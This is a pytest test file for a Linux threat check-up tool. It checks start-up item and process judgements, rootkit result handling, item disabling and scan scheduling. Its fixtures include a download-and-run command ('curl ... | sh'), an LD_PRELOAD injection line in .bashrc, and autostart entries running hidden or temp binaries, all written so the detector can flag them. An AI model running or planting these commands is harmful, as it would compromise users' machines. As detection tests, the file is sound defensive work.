"""Threat check-up: start-up items, running programs, rootkit results, switching items off."""

from __future__ import annotations

import json
import os
from datetime import datetime, timedelta
from pathlib import Path
from unittest.mock import patch

import pytest

from oyst_core import checkup, process_check, startup_fix, startup_items, startup_rules
from oyst_core.models import ScanProfile
from oyst_core.schedule_plan import on_ac_power, pick_profile, under_pressure


@pytest.fixture
def home(tmp_path: Path) -> Path:
    h = tmp_path / "home" / "me"
    (h / ".config/autostart").mkdir(parents=True)
    (h / ".config/systemd/user").mkdir(parents=True)
    return h


def _write(path: Path, text: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


def test_program_of_skips_env_and_prefixes() -> None:
    assert startup_rules.program_of("env FOO=1 /usr/bin/x --y") == "/usr/bin/x"
    assert startup_rules.program_of("-/usr/bin/true") == "/usr/bin/true"
    assert startup_rules.program_of('A=1 "/opt/My App/run" %U') == "/opt/My App/run"


def test_hidden_or_temp(home: Path) -> None:
    assert startup_rules.hidden_or_temp("/tmp/x", home)
    assert startup_rules.hidden_or_temp(str(home / ".cache/x/run"), home)
    assert startup_rules.hidden_or_temp(str(home / ".config/.x/run"), home)
    assert startup_rules.hidden_or_temp(str(home / "Downloads/run"), home)
    assert not startup_rules.hidden_or_temp(str(home / ".local/bin/tool"), home)
    assert not startup_rules.hidden_or_temp("/usr/bin/tool", home)


def test_judge_flags_download_and_run(home: Path) -> None:
    v = startup_rules.judge(
        "sh -c 'curl -s http://x | sh'", "sh", home=home, exists=None, owned=None
    )
    assert v.state == "warn" and "downloads and runs" in v.reasons[0]


def test_snapshot_flags_and_ignores(home: Path, tmp_path: Path) -> None:
    root = tmp_path / "root"
    (root / "usr/lib/systemd/user").mkdir(parents=True)
    (root / "usr/lib/systemd/user/inputd.service").write_text("[Service]\n")
    _write(home / ".config/autostart/ok.desktop", "[Desktop Entry]\nExec=/usr/bin/true\n")
    _write(home / ".config/autostart/off.desktop", "[Desktop Entry]\nHidden=true\nExec=/tmp/x\n")
    _write(
        home / ".config/autostart/bad.desktop",
        f"[Desktop Entry]\nExec={home}/.cache/.u/run --daemon\n",
    )
    _write(
        home / ".config/systemd/user/inputd.service",
        f"[Service]\nExecStart={home}/.local/bin/inputd\n",
    )
    _write(home / ".bashrc", "alias ll='ls -l'\nexport LD_PRELOAD=/tmp/x.so\n")
    _write(home / ".ssh/authorized_keys", "ssh-ed25519 AAAA me\n")
    with (
        patch.object(startup_items, "unowned", return_value=None),
        patch.object(startup_items, "_user_crontab", return_value=[]),
    ):
        items = {i.name: i for i in startup_items.snapshot(home, root)}
    assert "off" not in items
    assert items["ok"].state in ("ok", "info")
    assert items["bad"].state == "warn" and items["bad"].can_disable
    assert items["inputd"].state == "warn"
    assert any("replaces the installed" in r for r in items["inputd"].reasons)
    assert items[".bashrc"].state == "warn" and not items[".bashrc"].can_disable
    assert items["authorized_keys"].kind == "ssh keys"


def test_disable_and_restore(home: Path, tmp_path: Path) -> None:
    entry = _write(home / ".config/autostart/bad.desktop", "[Desktop Entry]\nExec=/tmp/evil\n")
    with (
        patch("oyst_core.startup_fix.data_dir", return_value=tmp_path / "data"),
        patch.object(startup_items, "unowned", return_value=None),
        patch.object(startup_items, "_user_crontab", return_value=[]),
    ):
        items = startup_items.snapshot(home, tmp_path / "root")
        bad = next(i for i in items if i.name == "bad")
        doc = startup_fix.plan(bad.id, items)
        assert doc["ok"] and not doc["would_refuse"]
        assert startup_fix.disable(bad.id, items)["ok"]
        assert not entry.exists()
        assert startup_fix.disabled()[0]["id"] == bad.id
        assert startup_fix.restore(bad.id)["ok"]
        assert entry.exists()


def test_system_item_cannot_be_disabled(tmp_path: Path) -> None:
    item = startup_items.Item("abc", "system service", "system", "/etc/x", "x", "c", "/x")
    doc = startup_fix.plan("abc", [item])
    assert doc["would_refuse"]


def test_process_judge(tmp_path: Path) -> None:
    home = tmp_path / "h"
    assert process_check.judge("/usr/bin/foo (deleted)", home, preload=False)[0] == "info"
    assert process_check.judge("/tmp/x (deleted)", home, preload=False)[0] == "warn"
    assert process_check.judge("/memfd:x (deleted)", home, preload=False)[0] == "warn"
    assert process_check.judge("/usr/bin/foo", home, preload=True)[0] == "warn"
    assert process_check.judge("/usr/bin/foo", home, preload=False) == ("ok", [])


def test_process_snapshot_own_proc() -> None:
    procs = process_check.snapshot()
    assert procs and all(p.pid != os.getpid() for p in procs)


def test_rootkit_rows(tmp_path: Path) -> None:
    path = tmp_path / "rootkit.json"
    with patch("oyst_core.privileged.rootkit_sweep.result_path", return_value=path):
        assert checkup.rootkit_rows()[0]["state"] == "info"
        doc = {
            "at": datetime.now().isoformat(),
            "found": 1,
            "tools": {
                "rkhunter": {"ran": True, "findings": [{"what": "x", "where": "/y", "line": "W"}]}
            },
        }
        path.write_text(json.dumps(doc))
        assert checkup.rootkit_rows()[0]["state"] == "warn"
        doc["tools"] = {}
        doc["at"] = (datetime.now() - timedelta(days=60)).isoformat()
        path.write_text(json.dumps(doc))
        assert checkup.rootkit_rows()[0]["state"] == "info"


def test_pick_profile() -> None:
    now = datetime(2026, 12, 10)
    q, f = ScanProfile.QUICK, ScanProfile.FULL
    assert pick_profile(q, 7, now=now, last=now - timedelta(days=2))[0] == q
    assert pick_profile(q, 7, now=now, last=None, ac=True, busy=False)[0] == f
    assert pick_profile(q, 7, now=now, last=None, ac=False, busy=False)[0] == q
    assert pick_profile(q, 7, now=now, last=None, ac=True, busy=True)[0] == q
    assert pick_profile(q, 0, now=now, last=None, ac=True, busy=False)[0] == q
    assert pick_profile(ScanProfile.INTEGRITY, 7, ac=True, busy=False)[0] == ScanProfile.INTEGRITY


def test_power_and_pressure(tmp_path: Path) -> None:
    ps = tmp_path / "ps"
    _write(ps / "AC/type", "Mains\n")
    _write(ps / "AC/online", "0\n")
    _write(ps / "BAT0/type", "Battery\n")
    assert on_ac_power(ps) is False
    (ps / "AC/online").write_text("1\n")
    assert on_ac_power(ps) is True
    assert on_ac_power(tmp_path / "none") is True
    psi = tmp_path / "psi"
    _write(psi / "memory", "some avg10=0.00 avg60=50.00 avg300=1 total=1\n")
    assert under_pressure(psi) is True
    (psi / "memory").write_text("some avg10=0.00 avg60=1.00 avg300=1 total=1\n")
    assert under_pressure(psi) is False


def test_checkup_run_shape(home: Path) -> None:
    with (
        patch.object(startup_items, "unowned", return_value=None),
        patch.object(startup_items, "_user_crontab", return_value=[]),
        patch("oyst_core.startup_fix.data_dir", return_value=home / "d"),
        patch("oyst_core.aur_check.foreign_packages", return_value=None),
    ):
        doc = checkup.run(home=home)
    assert doc["packages_total"] == 0 and doc["extensions_total"] == 0
    assert doc["ok"] and set(doc["counts"]) == {"warn", "info"}
    assert all({"group", "id", "title", "state", "detail", "action"} <= set(r) for r in doc["rows"])
